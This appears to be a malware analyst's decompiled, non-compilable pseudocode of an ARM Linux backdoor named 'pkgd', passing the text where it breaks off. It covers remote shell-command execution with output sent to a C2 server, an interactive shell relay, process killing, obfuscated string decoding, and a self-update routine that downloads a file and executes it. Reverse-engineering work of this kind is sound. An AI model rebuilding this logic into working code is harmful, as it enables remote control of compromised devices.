/* pkgd (STD000 v5) ARMv7l - Esecuzione comandi, shell interattiva, aggiornamento.
 * Pseudocodice da analisi statica, non compilabile. Solo funzioni del malware.
 * I nomi sono assegnati in analisi; quelli con suffisso numerico hanno funzione non confermata. */

/* ==== shell_command_thread  @0x0001d940 ==== */
undefined4 shell_command_thread(undefined4 *param_1)

{
  run_shell_command(param_1[2],*param_1,param_1[1]);
  thunk_FUN_000463a8(param_1[2]);
  thunk_FUN_000463a8(param_1);
  return 0;
}

/* ==== run_shell_command  @0x0001d620 ==== */
void run_shell_command(undefined4 param_1,int param_2,int param_3)

{
  int iVar1;
  uint uVar2;
  undefined1 *puVar3;
  int *piVar4;
  int iVar5;
  int iVar6;
  uint uVar7;
  uint uVar8;
  int iVar9;
  longlong lVar10;
  undefined8 uVar11;
  undefined4 local_403c;
  undefined4 local_4038;
  int local_4034;
  undefined4 local_4030;
  undefined2 local_402c;
  ushort local_402a;
  undefined1 local_4028 [16388];
  
  local_403c = 0;
  iVar1 = FUN_0004f374(&local_4038);
  if (iVar1 != 0) {
    return;
  }
  iVar1 = FUN_0004a824();
  uVar7 = 0;
  if (iVar1 == 0) {
    FUN_0004f3ec(0,0);
    FUN_0004f240(local_4034,1);
    FUN_0004f240(local_4034,2);
    close(local_4038);
    if (2 < param_2) {
      close(param_2);
    }
    if (2 < local_4034) {
      close();
    }
    FUN_0004a760(*(undefined4 *)(DAT_0001d938 + 0x1d8d0),*(undefined4 *)(DAT_0001d938 + 0x1d8d4),
                 *(undefined4 *)(DAT_0001d938 + 0x1d8d8),param_1,0);
    FUN_0004f1fc(0x7f);
    goto LAB_0001d8e4;
  }
  close(local_4034);
  if (iVar1 < 0) {
    close(local_4038);
    return;
  }
  lVar10 = time(0);
  local_4030 = local_4038;
  local_402c = 1;
  uVar8 = (uint)(lVar10 + 8);
  iVar9 = (int)((ulonglong)(lVar10 + 8) >> 0x20);
  do {
    while( true ) {
      uVar11 = time(0);
      iVar6 = (int)((ulonglong)uVar11 >> 0x20);
      uVar2 = (uint)uVar11;
      if ((int)(iVar6 - (iVar9 + (uint)(uVar2 < uVar8))) < 0 ==
          (SBORROW4(iVar6,iVar9) != SBORROW4(iVar6 - iVar9,(uint)(uVar2 < uVar8))))
      goto LAB_0001d71c;
      iVar6 = (uVar8 - uVar2) * 1000;
      if (499 < iVar6) {
        iVar6 = 500;
      }
      iVar6 = FUN_0004a9e0(&local_4030,1,iVar6);
      if (iVar6 < 0) break;
      if (iVar6 == 0) {
        iVar5 = FUN_0004a9ac(iVar1,&local_403c,1);
        iVar6 = DAT_0001d934;
        uVar2 = DAT_0001d928;
        if (iVar5 == iVar1) goto LAB_0001d80c;
      }
      else if ((((local_402a & 0x11) == 0) ||
               (iVar6 = read(local_4038,local_4028 + uVar7,0x3fff - uVar7), iVar6 < 1)) ||
              (uVar7 = uVar7 + iVar6, DAT_0001d928 < uVar7)) goto LAB_0001d71c;
    }
    piVar4 = (int *)FUN_00045598();
  } while (*piVar4 == 4);
LAB_0001d71c:
  close(local_4038);
  iVar9 = FUN_0004a9ac(iVar1,&local_403c,1);
  if (iVar9 == 0) {
    FUN_0004abe8(-iVar1,9);
    FUN_0004abe8(iVar1,9);
  }
  FUN_0004a9ac(iVar1,&local_403c,0);
  goto LAB_0001d74c;
  while (uVar7 = uVar7 + iVar1, uVar7 <= uVar2) {
LAB_0001d80c:
    iVar1 = read(local_4038,local_4028 + uVar7,iVar6 - uVar7);
    if (iVar1 < 1) break;
  }
  close(local_4038);
LAB_0001d74c:
  if (param_3 != 0) {
    return;
  }
  if (uVar7 == 0) {
    iVar1 = 2;
    uVar7 = 1;
    local_4028[0] = 10;
  }
  else {
    iVar1 = uVar7 + 1;
  }
  puVar3 = (undefined1 *)thunk_FUN_000472c4(iVar1);
  if (puVar3 != (undefined1 *)0x0) {
    *puVar3 = 0x1c;
    memcpy(puVar3 + 1,local_4028,uVar7);
    FUN_0004e184(DAT_0001d92c + 0x1d7a0);
    iVar1 = c2_send(param_2,puVar3,iVar1);
    if (iVar1 != 0) {
      send(param_2,local_4028,uVar7,0x4000);
    }
    FUN_0004e7a4(DAT_0001d930 + 0x1d7c4);
    thunk_FUN_000463a8(puVar3);
    return;
  }
LAB_0001d8e4:
  iVar1 = DAT_0001d93c + 0x1d8f0;
  FUN_0004e184(iVar1);
  send(param_2,local_4028,uVar7,0x4000);
  FUN_0004e7a4(iVar1);
  return;
}

/* ==== interactive_shell_reader  @0x0001d518 ==== */
undefined4 interactive_shell_reader(undefined4 *param_1)

{
  int iVar1;
  undefined1 *puVar2;
  int iVar3;
  int iVar4;
  undefined1 local_21 [5];
  
  iVar1 = thunk_FUN_000472c4(0x1000);
  if (iVar1 != 0) {
    iVar4 = DAT_0001d614 + 0x1d544;
    while( true ) {
      iVar3 = read(param_1[1],iVar1,0x1000);
      if ((iVar3 < 1) ||
         (puVar2 = (undefined1 *)thunk_FUN_000472c4(iVar3 + 1), puVar2 == (undefined1 *)0x0)) break;
      *puVar2 = 0x23;
      memcpy(puVar2 + 1,iVar1,iVar3);
      FUN_0004e184(iVar4);
      c2_send(*param_1,puVar2,iVar3 + 1);
      FUN_0004e7a4(iVar4);
      thunk_FUN_000463a8(puVar2);
    }
    thunk_FUN_000463a8(iVar1);
    if (param_1[2] == *(int *)(DAT_0001d618 + 0x1d5c4)) {
      iVar1 = DAT_0001d61c + 0x1d5f0;
      local_21[0] = 0x25;
      FUN_0004e184(iVar1);
      c2_send(*param_1,local_21,1);
      FUN_0004e7a4(iVar1);
    }
  }
  thunk_FUN_000463a8(param_1);
  return 0;
}

/* ==== close_shell  @0x0001d96c ==== */
void close_shell(void)

{
  int iVar1;
  int *piVar2;
  
  piVar2 = (int *)(DAT_0001da4c + 0x1d97c);
  iVar1 = *piVar2;
  if (-1 < iVar1) {
    if (*(int *)(DAT_0001da50 + 0x1d990) < 0) {
      write(iVar1,DAT_0001da6c + 0x1da44,1);
      iVar1 = *piVar2;
    }
    close(iVar1);
    *(undefined4 *)(DAT_0001da54 + 0x1d9ac) = 0xffffffff;
  }
  piVar2 = (int *)(DAT_0001da58 + 0x1d9b8);
  if (-1 < *piVar2) {
    write(*piVar2,DAT_0001da5c + 0x1d9d0,1);
    close(*piVar2);
    *piVar2 = -1;
  }
  piVar2 = (int *)(DAT_0001da60 + 0x1d9ec);
  if (0 < *piVar2) {
    FUN_0004f504(DAT_0001da64);
    FUN_0004abe8(-*piVar2,9);
    FUN_0004abe8(*piVar2,9);
    *piVar2 = -1;
  }
  *(undefined4 *)(DAT_0001da68 + 0x1da30) = 0;
  return;
}

/* ==== signal_shell  @0x0001da70 ==== */
void signal_shell(int param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  int *piVar8;
  int iVar9;
  int iVar10;
  int iVar11;
  bool bVar12;
  undefined1 uStack_a89;
  int local_a88;
  int local_a84;
  undefined1 auStack_a80 [64];
  undefined1 auStack_a40 [512];
  int local_840 [513];
  
  iVar10 = DAT_0001dd10;
  iVar7 = DAT_0001dd0c;
  if (*(int *)(DAT_0001dd08 + 0x1da7c) < 1) {
    return;
  }
  iVar9 = 1;
  local_840[0] = *(int *)(DAT_0001dd08 + 0x1da7c);
  iVar4 = DAT_0001dd14 + 0x1dac8;
  iVar5 = DAT_0001dd18 + 0x1dacc;
  iVar11 = 0;
  do {
    iVar1 = FUN_00045094(*(undefined4 *)(iVar7 + 0x1dad8));
    if (iVar1 == 0) break;
    bVar12 = false;
LAB_0001daf0:
    iVar2 = FUN_000450dc(iVar1);
    if (iVar2 != 0) {
      while( true ) {
        if (iVar9 == 0x200) goto LAB_0001dc44;
        if ((9 < *(byte *)(iVar2 + 0x13) - 0x30) || (iVar2 = FUN_0004be24(iVar2 + 0x13), iVar2 < 1))
        goto LAB_0001daf0;
        if (0 < iVar9) {
          iVar6 = 0;
          piVar8 = local_840;
          do {
            iVar6 = iVar6 + 1;
            if (iVar2 == *piVar8) goto LAB_0001daf0;
            piVar8 = piVar8 + 1;
          } while (iVar6 != iVar9);
        }
        snprintf(auStack_a80,0x40,*(undefined4 *)(iVar10 + 0x1daec),iVar2);
        local_a88 = 0;
        local_a84 = 0;
        iVar6 = FUN_0004b788(auStack_a80,iVar4);
        if (iVar6 == 0) goto LAB_0001daf0;
        iVar3 = FUN_0004b620(auStack_a40,0x200,iVar6);
        if (iVar3 == 0) break;
        FUN_0004b3f0(iVar6);
        iVar6 = FUN_0004caf0(auStack_a40,0x29);
        if (((iVar6 == 0) ||
            (iVar6 = FUN_0004bbdc(iVar6 + 1,iVar5,&uStack_a89,&local_a88,&local_a84), iVar6 != 3))
           || (iVar9 < 1)) goto LAB_0001daf0;
        iVar6 = 0;
        piVar8 = local_840;
        while( true ) {
          iVar6 = iVar6 + 1;
          if (*piVar8 == local_a88 || *piVar8 == local_a84) break;
          piVar8 = piVar8 + 1;
          if (iVar9 == iVar6) goto LAB_0001daf0;
        }
        local_840[iVar9] = iVar2;
        iVar2 = FUN_000450dc(iVar1);
        iVar9 = iVar9 + 1;
        bVar12 = true;
        if (iVar2 == 0) goto LAB_0001dc44;
      }
      FUN_0004b3f0(iVar6);
      goto LAB_0001daf0;
    }
LAB_0001dc44:
    FUN_00045070(iVar1);
    if (!bVar12) break;
    iVar2 = iVar11 + 1;
    bVar12 = SBORROW4(iVar2,7);
    iVar1 = iVar11 + -6;
    if (iVar2 < 8) {
      bVar12 = SBORROW4(iVar9,0x200);
      iVar1 = iVar9 + -0x200;
    }
    iVar11 = iVar2;
  } while (iVar1 < 0 != bVar12);
  if (1 < iVar9) {
    piVar8 = local_840;
    iVar7 = 1;
    do {
      piVar8 = piVar8 + 1;
      iVar10 = *piVar8;
      FUN_0004abe8(iVar10,param_1);
      iVar7 = iVar7 + 1;
      FUN_0004abe8(-iVar10,param_1);
    } while (iVar7 != iVar9);
    return;
  }
  if (param_1 != 2) {
    return;
  }
  piVar8 = (int *)(DAT_0001dd1c + 0x1dcdc);
  FUN_0004abe8(-*piVar8,2);
  FUN_0004abe8(*piVar8,2);
  return;
}

/* ==== restart_self  @0x00032100 ==== */
undefined4 restart_self(void)

{
  uint uVar1;
  int iVar2;
  int iVar3;
  undefined2 uVar4;
  int iVar5;
  int iVar6;
  char *pcVar7;
  char *pcVar8;
  byte *pbVar9;
  int iVar10;
  char *pcVar11;
  int iVar12;
  char *pcVar13;
  byte *pbVar14;
  uint uVar15;
  undefined4 uVar16;
  uint uVar17;
  byte *pbVar18;
  char *pcVar19;
  char cVar20;
  char *pcVar21;
  uint uVar22;
  bool bVar23;
  char *pcStack_1e90;
  char acStack_1e70 [256];
  undefined1 auStack_1d70 [320];
  undefined1 auStack_1c30 [512];
  char acStack_1a30 [512];
  undefined1 auStack_1830 [1024];
  byte abStack_1430 [1024];
  char acStack_1030 [4100];
  
  FUN_00021078();
  engine_stop();
  install_persistence();
  iVar5 = FUN_0004f1fc(0);
  uVar1 = DAT_00032858;
  iVar12 = DAT_00032854;
  iVar6 = DAT_00032850;
  iVar10 = DAT_0003284c;
  uVar15 = DAT_00032848;
  pcVar19 = acStack_1030;
  if (*(int *)(DAT_00032824 + 0x32128) == 0) {
    pbVar9 = (byte *)(DAT_00032840 + 0x3259b);
    pcVar21 = (char *)(DAT_00032844 + 0x3259f);
    *(int *)(DAT_00032824 + 0x32128) = 1;
    do {
      uVar17 = iVar10 * (uVar15 + iVar6 + (uVar15 + iVar6 >> 0xd));
      pbVar9 = pbVar9 + 1;
      uVar17 = uVar17 + (uVar17 >> 0x11) & 7;
      uVar22 = iVar10 * (uVar15 + (uVar15 >> 0xd));
      uVar15 = uVar15 + iVar12;
      pcVar21 = pcVar21 + 1;
      *pcVar21 = (*pbVar9 << (8 - uVar17 & 0xff) | *pbVar9 >> uVar17) -
                 ((char)uVar22 + (char)(uVar22 >> 0x11));
      iVar3 = DAT_00032860;
      iVar2 = DAT_0003285c;
    } while (uVar15 != uVar1);
    pcVar21 = (char *)(DAT_0003285c + 0x32618);
    *(undefined1 *)(DAT_0003285c + 0x32670) = 0;
    iVar10 = DAT_00032864;
    *(char **)(iVar3 + 0x32628) = pcVar21;
    iVar6 = 1;
    do {
      pcVar7 = pcVar21 + 1;
      bVar23 = iVar6 == 5;
      if (iVar6 < 6) {
        bVar23 = *pcVar21 == '\0';
      }
      if (bVar23) {
        *(char **)(iVar10 + 0x3263c + iVar6 * 4) = pcVar7;
        iVar6 = iVar6 + 1;
      }
      pcVar21 = pcVar7;
    } while (pcVar7 != (char *)(iVar2 + 0x32670));
    iVar10 = DAT_00032868 + 0x32660;
  }
  else {
    iVar10 = *(int *)(DAT_00032828 + 0x32154);
  }
  iVar6 = strlen(iVar10);
  iVar10 = FUN_0004ca38(iVar5,iVar10,iVar6);
  if (iVar10 == 0) {
    cVar20 = *(char *)(iVar5 + iVar6);
    pcVar21 = (char *)(iVar5 + iVar6);
    if (cVar20 != '\0') {
      pcVar7 = (char *)strchr(pcVar21,0x2f);
      pcVar8 = (char *)strchr(pcVar21,0x3a);
      if ((pcVar8 == (char *)0x0) || (pcVar7 != (char *)0x0 && pcVar7 <= pcVar8)) {
        if (cVar20 == '/') {
          pcVar21 = acStack_1e70;
        }
        else {
          iVar10 = 0;
          pcVar8 = acStack_1e70;
          do {
            *pcVar8 = cVar20;
            pcVar21 = pcVar21 + 1;
            cVar20 = *pcVar21;
            iVar10 = iVar10 + 1;
            pcVar8 = pcVar8 + 1;
          } while (iVar10 != 0xff && (cVar20 != '\0' && cVar20 != '/'));
          pcVar21 = acStack_1e70 + iVar10;
        }
        uVar15 = 0x50;
        *pcVar21 = '\0';
      }
      else {
        if (pcVar21 < pcVar8) {
          uVar15 = 0;
          pcVar11 = acStack_1e70;
          do {
            pcVar13 = pcVar21 + 1;
            uVar15 = uVar15 + 1;
            bVar23 = 0xfe < uVar15;
            if (uVar15 != 0xff) {
              bVar23 = pcVar13 <= pcVar8;
            }
            *pcVar11 = *pcVar21;
            pcVar11 = pcVar11 + 1;
            pcVar21 = pcVar13;
          } while (bVar23 && (uVar15 != 0xff && pcVar8 != pcVar13));
          pcVar21 = acStack_1e70 + uVar15;
        }
        else {
          pcVar21 = acStack_1e70;
        }
        *pcVar21 = '\0';
        uVar15 = FUN_0004be24(pcVar8 + 1);
        if (DAT_0003282c < uVar15 - 1) {
          return 0xffffffff;
        }
      }
      pcVar21 = acStack_1e70;
      if (acStack_1e70[0] != '\0') {
        if (pcVar7 == (char *)0x0) {
          iVar10 = 1;
          acStack_1a30[0] = '/';
          acStack_1a30[1] = '\0';
        }
        else {
          cVar20 = *pcVar7;
          if (cVar20 == '\0') goto LAB_00032800;
          iVar10 = 0;
          pcVar8 = acStack_1a30;
          do {
            *pcVar8 = cVar20;
            pcVar7 = pcVar7 + 1;
            cVar20 = *pcVar7;
            iVar10 = iVar10 + 1;
            if (cVar20 == '\0') break;
            pcVar8 = pcVar8 + 1;
          } while (iVar10 != DAT_00032830);
        }
        acStack_1a30[iVar10] = '\0';
        while( true ) {
          pcStack_1e90 = acStack_1a30;
          pcVar19[0] = '\0';
          pcVar19[1] = '\0';
          pcVar19[2] = '\0';
          pcVar19[3] = '\0';
          iVar10 = FUN_00031928(auStack_1d70,pcVar19,0x140,pcVar21);
          if ((iVar10 == 0) ||
             ((uVar15 != 0x50 &&
              ((iVar10 = FUN_000318f4(auStack_1d70,pcVar19,0x140,0x3a), iVar10 == 0 ||
               (iVar10 = FUN_0003197c(auStack_1d70,pcVar19,0x140,uVar15), iVar10 == 0)))))) break;
          pcVar21[-0xffffffff00000010] = '\0';
          pcVar21[-0xffffffff0000000f] = '\0';
          pcVar21[-0xffffffff0000000e] = '\0';
          pcVar21[-0xffffffff0000000d] = '\0';
          pcVar21[-0xffffffff0000000c] = '\0';
          pcVar21[-0xffffffff0000000b] = '\0';
          pcVar21[-0xffffffff0000000a] = '\0';
          pcVar21[-0xffffffff00000009] = '\0';
          pcVar21[-0xffffffff00000008] = '\0';
          pcVar21[-0xffffffff00000007] = '\0';
          pcVar21[-0xffffffff00000006] = '\0';
          pcVar21[-0xffffffff00000005] = '\0';
          pcVar21[-0xffffffff00000004] = '\0';
          pcVar21[-0xffffffff00000003] = '\0';
          pcVar21[-0xffffffff00000002] = '\0';
          pcVar21[-0xffffffff00000001] = '\0';
          pcVar19[-0xffffffff00000e50] = '\x02';
          pcVar19[-0xffffffff00000e4f] = '\0';
          uVar4 = htons(uVar15 & 0xffff);
          *(undefined2 *)(pcVar19 + -0xe4e) = uVar4;
          iVar6 = resolve_over_tls(pcVar21,pcVar21 + -0xc);
          iVar10 = DAT_00032834;
          if (iVar6 != 0) {
            return 0xffffffff;
          }
          iVar6 = FUN_0004f3bc(*(undefined4 *)(DAT_00032834 + 0x323c0),auStack_1c30,DAT_00032830);
          if (iVar6 < 0) {
            return 0xffffffff;
          }
          pcVar19[iVar6 + -0xc00] = '\0';
          FUN_0004f4f0(auStack_1c30);
          pbVar9 = (byte *)socket(2,1,0);
          if ((int)pbVar9 < 0) {
            return 0xffffffff;
          }
          iVar6 = FUN_00047db4(pbVar9,pcVar21 + -0x10,0x10);
          if (iVar6 != 0) {
LAB_000327b0:
            close(pbVar9);
            return 0xffffffff;
          }
          pcVar21 = pcVar21 + -0x14;
          uVar16 = *(undefined4 *)(iVar10 + 0x323b4);
          pcVar19[-0xffffffff00000e54] = '\0';
          pcVar19[-0xffffffff00000e53] = '\0';
          pcVar19[-0xffffffff00000e52] = '\0';
          pcVar19[-0xffffffff00000e51] = '\0';
          iVar6 = FUN_00031928(auStack_1830,pcVar21,0x400,uVar16);
          if (((((iVar6 == 0) ||
                (iVar6 = FUN_00031928(auStack_1830,pcVar21,0x400,pcStack_1e90), iVar6 == 0)) ||
               (iVar6 = FUN_00031928(auStack_1830,pcVar21,0x400,*(undefined4 *)(iVar10 + 0x323b8)),
               iVar6 == 0)) ||
              ((iVar6 = FUN_00031928(auStack_1830,pcVar21,0x400,auStack_1d70), iVar6 == 0 ||
               (iVar10 = FUN_00031928(auStack_1830,pcVar21,0x400,*(undefined4 *)(iVar10 + 0x323bc)),
               iVar10 == 0)))) ||
             ((iVar10 = send(pbVar9,auStack_1830,*(undefined4 *)(pcVar19 + -0xe54),0),
              iVar10 < 0 ||
              (iVar10 = open(auStack_1c30,DAT_0003283c,DAT_00032838), iVar10 < 0))))
          goto LAB_000327b0;
          pcVar21 = (char *)0x0;
          pcVar7 = pcVar21;
LAB_000324e0:
          iVar6 = FUN_00049a20(pbVar9,pcVar19,0x1000,0);
          if (0 < iVar6) {
            if (3 < iVar6) {
              iVar12 = 0;
              pcVar8 = pcVar19;
              do {
                if (((*pcVar8 == '\r') && (pcVar8[1] == '\n')) &&
                   ((pcVar8[2] == '\r' && (pcVar8[3] == '\n')))) {
                  if (pcVar7 == (char *)0x1) goto LAB_00032684;
                  iVar6 = iVar6 - (iVar12 + 4);
                  if (iVar6 < 1) {
                    pcVar7 = (char *)0x1;
                  }
                  else {
                    iVar12 = write(iVar10,pcVar19 + iVar12 + 4,iVar6);
                    if (iVar12 < 0) goto LAB_000327a8;
                    pcVar21 = pcVar21 + iVar6;
                    pcVar7 = (char *)0x1;
                  }
                  goto LAB_000324e0;
                }
                iVar12 = iVar12 + 1;
                pcVar8 = pcVar8 + 1;
              } while (iVar6 + -3 != iVar12);
            }
            if (pcVar7 != (char *)0x0) {
LAB_00032684:
              iVar12 = write(iVar10,pcVar19,iVar6);
              if (iVar12 < 0) goto LAB_000327a8;
              pcVar21 = pcVar21 + iVar6;
            }
            goto LAB_000324e0;
          }
          close(iVar10);
          close(pbVar9);
          if ((int)pcVar21 < 0x3e9) {
            return 0;
          }
          FUN_0004aca0(auStack_1c30,DAT_00032838);
          iVar10 = open(*(undefined4 *)(DAT_0003286c + 0x326f4),0);
          if (iVar10 < 0) {
            memset(abStack_1430,0,0x400);
          }
          else {
            pbVar9 = abStack_1430;
            iVar6 = read(iVar10,pbVar9,DAT_00032870);
            close(iVar10);
            if ((-1 < iVar6) && (pcVar19[iVar6 + -0x400] = '\0', iVar6 != 0)) {
              pbVar14 = pbVar9;
              do {
                pbVar18 = pbVar14 + 1;
                if (*pbVar14 == 0) {
                  *pbVar14 = 0x20;
                }
                pbVar14 = pbVar18;
              } while (pbVar9 + iVar6 != pbVar18);
            }
            uVar15 = (uint)(byte)pcVar19[-0x400];
            pcVar21 = (char *)(uVar15 & 0xdf);
            if ((pcVar19[-0x400] & 0xdfU) != 0) {
              pcVar21 = (char *)0x0;
              pbVar14 = pbVar9;
              do {
                pbVar14 = pbVar14 + 1;
                uVar15 = (uint)*pbVar14;
                pcVar21 = pcVar21 + 1;
              } while ((*pbVar14 & 0xdf) != 0);
            }
            if (uVar15 == 0x20) {
              pcVar21 = pcVar21 + 1;
              uVar15 = (uint)(byte)(pcVar19 + (int)pcVar21)[-0x400];
            }
            if (uVar15 != 0) {
              iVar6 = FUN_0004a824();
              if (iVar6 != 0) {
                return 0;
              }
              FUN_0004a760(auStack_1c30,auStack_1c30,pbVar9 + (int)pcVar21,0);
              FUN_0004f1fc(0);
LAB_000327a8:
              close(iVar10);
              goto LAB_000327b0;
            }
          }
          iVar10 = FUN_0004a824();
          if (iVar10 != 0) {
            return 0;
          }
          FUN_0004a760(auStack_1c30,auStack_1c30,0);
          FUN_0004f1fc(0);
          uVar15 = 0;
          pcVar19 = (char *)0x0;
LAB_00032800:
          acStack_1a30[0] = '/';
          acStack_1a30[1] = '\0';
        }
      }
    }
  }
  return 0xffffffff;
}

/* ==== update_from_url  @0x00032118 ==== */
undefined4 update_from_url(int param_1)

{
  uint uVar1;
  int iVar2;
  int iVar3;
  undefined2 uVar4;
  int iVar5;
  char *pcVar6;
  char *pcVar7;
  byte *pbVar8;
  int iVar9;
  char *pcVar10;
  int iVar11;
  char *pcVar12;
  byte *pbVar13;
  uint uVar14;
  undefined4 uVar15;
  uint uVar16;
  byte *pbVar17;
  char *pcVar18;
  char cVar19;
  char *pcVar20;
  uint uVar21;
  bool bVar22;
  char *local_1e88;
  char local_1e68 [256];
  undefined1 auStack_1d68 [320];
  undefined1 auStack_1c28 [512];
  char local_1a28 [512];
  undefined1 auStack_1828 [1024];
  byte local_1428 [1024];
  char local_1028 [4100];
  
  uVar1 = DAT_00032858;
  iVar11 = DAT_00032854;
  iVar5 = DAT_00032850;
  iVar9 = DAT_0003284c;
  uVar14 = DAT_00032848;
  pcVar18 = local_1028;
  if (*(int *)(DAT_00032824 + 0x32128) == 0) {
    pbVar8 = (byte *)(DAT_00032840 + 0x3259b);
    pcVar20 = (char *)(DAT_00032844 + 0x3259f);
    *(int *)(DAT_00032824 + 0x32128) = 1;
    do {
      uVar16 = iVar9 * (uVar14 + iVar5 + (uVar14 + iVar5 >> 0xd));
      pbVar8 = pbVar8 + 1;
      uVar16 = uVar16 + (uVar16 >> 0x11) & 7;
      uVar21 = iVar9 * (uVar14 + (uVar14 >> 0xd));
      uVar14 = uVar14 + iVar11;
      pcVar20 = pcVar20 + 1;
      *pcVar20 = (*pbVar8 << (8 - uVar16 & 0xff) | *pbVar8 >> uVar16) -
                 ((char)uVar21 + (char)(uVar21 >> 0x11));
      iVar3 = DAT_00032860;
      iVar2 = DAT_0003285c;
    } while (uVar14 != uVar1);
    pcVar20 = (char *)(DAT_0003285c + 0x32618);
    *(undefined1 *)(DAT_0003285c + 0x32670) = 0;
    iVar9 = DAT_00032864;
    *(char **)(iVar3 + 0x32628) = pcVar20;
    iVar5 = 1;
    do {
      pcVar6 = pcVar20 + 1;
      bVar22 = iVar5 == 5;
      if (iVar5 < 6) {
        bVar22 = *pcVar20 == '\0';
      }
      if (bVar22) {
        *(char **)(iVar9 + 0x3263c + iVar5 * 4) = pcVar6;
        iVar5 = iVar5 + 1;
      }
      pcVar20 = pcVar6;
    } while (pcVar6 != (char *)(iVar2 + 0x32670));
    iVar9 = DAT_00032868 + 0x32660;
  }
  else {
    iVar9 = *(int *)(DAT_00032828 + 0x32154);
  }
  iVar5 = strlen(iVar9);
  iVar9 = FUN_0004ca38(param_1,iVar9,iVar5);
  if (iVar9 == 0) {
    cVar19 = *(char *)(param_1 + iVar5);
    pcVar20 = (char *)(param_1 + iVar5);
    if (cVar19 != '\0') {
      pcVar6 = (char *)strchr(pcVar20,0x2f);
      pcVar7 = (char *)strchr(pcVar20,0x3a);
      if ((pcVar7 == (char *)0x0) || (pcVar6 != (char *)0x0 && pcVar6 <= pcVar7)) {
        if (cVar19 == '/') {
          pcVar20 = local_1e68;
        }
        else {
          iVar9 = 0;
          pcVar7 = local_1e68;
          do {
            *pcVar7 = cVar19;
            pcVar20 = pcVar20 + 1;
            cVar19 = *pcVar20;
            iVar9 = iVar9 + 1;
            pcVar7 = pcVar7 + 1;
          } while (iVar9 != 0xff && (cVar19 != '\0' && cVar19 != '/'));
          pcVar20 = local_1e68 + iVar9;
        }
        uVar14 = 0x50;
        *pcVar20 = '\0';
      }
      else {
        if (pcVar20 < pcVar7) {
          uVar14 = 0;
          pcVar10 = local_1e68;
          do {
            pcVar12 = pcVar20 + 1;
            uVar14 = uVar14 + 1;
            bVar22 = 0xfe < uVar14;
            if (uVar14 != 0xff) {
              bVar22 = pcVar12 <= pcVar7;
            }
            *pcVar10 = *pcVar20;
            pcVar10 = pcVar10 + 1;
            pcVar20 = pcVar12;
          } while (bVar22 && (uVar14 != 0xff && pcVar7 != pcVar12));
          pcVar20 = local_1e68 + uVar14;
        }
        else {
          pcVar20 = local_1e68;
        }
        *pcVar20 = '\0';
        uVar14 = FUN_0004be24(pcVar7 + 1);
        if (DAT_0003282c < uVar14 - 1) {
          return 0xffffffff;
        }
      }
      pcVar20 = local_1e68;
      if (local_1e68[0] != '\0') {
        if (pcVar6 == (char *)0x0) {
          iVar9 = 1;
          local_1a28[0] = '/';
          local_1a28[1] = '\0';
        }
        else {
          cVar19 = *pcVar6;
          if (cVar19 == '\0') goto LAB_00032800;
          iVar9 = 0;
          pcVar7 = local_1a28;
          do {
            *pcVar7 = cVar19;
            pcVar6 = pcVar6 + 1;
            cVar19 = *pcVar6;
            iVar9 = iVar9 + 1;
            if (cVar19 == '\0') break;
            pcVar7 = pcVar7 + 1;
          } while (iVar9 != DAT_00032830);
        }
        local_1a28[iVar9] = '\0';
        while( true ) {
          local_1e88 = local_1a28;
          pcVar18[0] = '\0';
          pcVar18[1] = '\0';
          pcVar18[2] = '\0';
          pcVar18[3] = '\0';
          iVar9 = FUN_00031928(auStack_1d68,pcVar18,0x140,pcVar20);
          if ((iVar9 == 0) ||
             ((uVar14 != 0x50 &&
              ((iVar9 = FUN_000318f4(auStack_1d68,pcVar18,0x140,0x3a), iVar9 == 0 ||
               (iVar9 = FUN_0003197c(auStack_1d68,pcVar18,0x140,uVar14), iVar9 == 0)))))) break;
          pcVar20[-0xffffffff00000010] = '\0';
          pcVar20[-0xffffffff0000000f] = '\0';
          pcVar20[-0xffffffff0000000e] = '\0';
          pcVar20[-0xffffffff0000000d] = '\0';
          pcVar20[-0xffffffff0000000c] = '\0';
          pcVar20[-0xffffffff0000000b] = '\0';
          pcVar20[-0xffffffff0000000a] = '\0';
          pcVar20[-0xffffffff00000009] = '\0';
          pcVar20[-0xffffffff00000008] = '\0';
          pcVar20[-0xffffffff00000007] = '\0';
          pcVar20[-0xffffffff00000006] = '\0';
          pcVar20[-0xffffffff00000005] = '\0';
          pcVar20[-0xffffffff00000004] = '\0';
          pcVar20[-0xffffffff00000003] = '\0';
          pcVar20[-0xffffffff00000002] = '\0';
          pcVar20[-0xffffffff00000001] = '\0';
          pcVar18[-0xffffffff00000e50] = '\x02';
          pcVar18[-0xffffffff00000e4f] = '\0';
          uVar4 = htons(uVar14 & 0xffff);
          *(undefined2 *)(pcVar18 + -0xe4e) = uVar4;
          iVar5 = resolve_over_tls(pcVar20,pcVar20 + -0xc);
          iVar9 = DAT_00032834;
          if (iVar5 != 0) {
            return 0xffffffff;
          }
          iVar5 = FUN_0004f3bc(*(undefined4 *)(DAT_00032834 + 0x323c0),auStack_1c28,DAT_00032830);
          if (iVar5 < 0) {
            return 0xffffffff;
          }
          pcVar18[iVar5 + -0xc00] = '\0';
          FUN_0004f4f0(auStack_1c28);
          pbVar8 = (byte *)socket(2,1,0);
          if ((int)pbVar8 < 0) {
            return 0xffffffff;
          }
          iVar5 = FUN_00047db4(pbVar8,pcVar20 + -0x10,0x10);
          if (iVar5 != 0) {
LAB_000327b0:
            close(pbVar8);
            return 0xffffffff;
          }
          pcVar20 = pcVar20 + -0x14;
          uVar15 = *(undefined4 *)(iVar9 + 0x323b4);
          pcVar18[-0xffffffff00000e54] = '\0';
          pcVar18[-0xffffffff00000e53] = '\0';
          pcVar18[-0xffffffff00000e52] = '\0';
          pcVar18[-0xffffffff00000e51] = '\0';
          iVar5 = FUN_00031928(auStack_1828,pcVar20,0x400,uVar15);
          if (((((iVar5 == 0) ||
                (iVar5 = FUN_00031928(auStack_1828,pcVar20,0x400,local_1e88), iVar5 == 0)) ||
               (iVar5 = FUN_00031928(auStack_1828,pcVar20,0x400,*(undefined4 *)(iVar9 + 0x323b8)),
               iVar5 == 0)) ||
              ((iVar5 = FUN_00031928(auStack_1828,pcVar20,0x400,auStack_1d68), iVar5 == 0 ||
               (iVar9 = FUN_00031928(auStack_1828,pcVar20,0x400,*(undefined4 *)(iVar9 + 0x323bc)),
               iVar9 == 0)))) ||
             ((iVar9 = send(pbVar8,auStack_1828,*(undefined4 *)(pcVar18 + -0xe54),0),
              iVar9 < 0 || (iVar9 = open(auStack_1c28,DAT_0003283c,DAT_00032838), iVar9 < 0)
              ))) goto LAB_000327b0;
          pcVar20 = (char *)0x0;
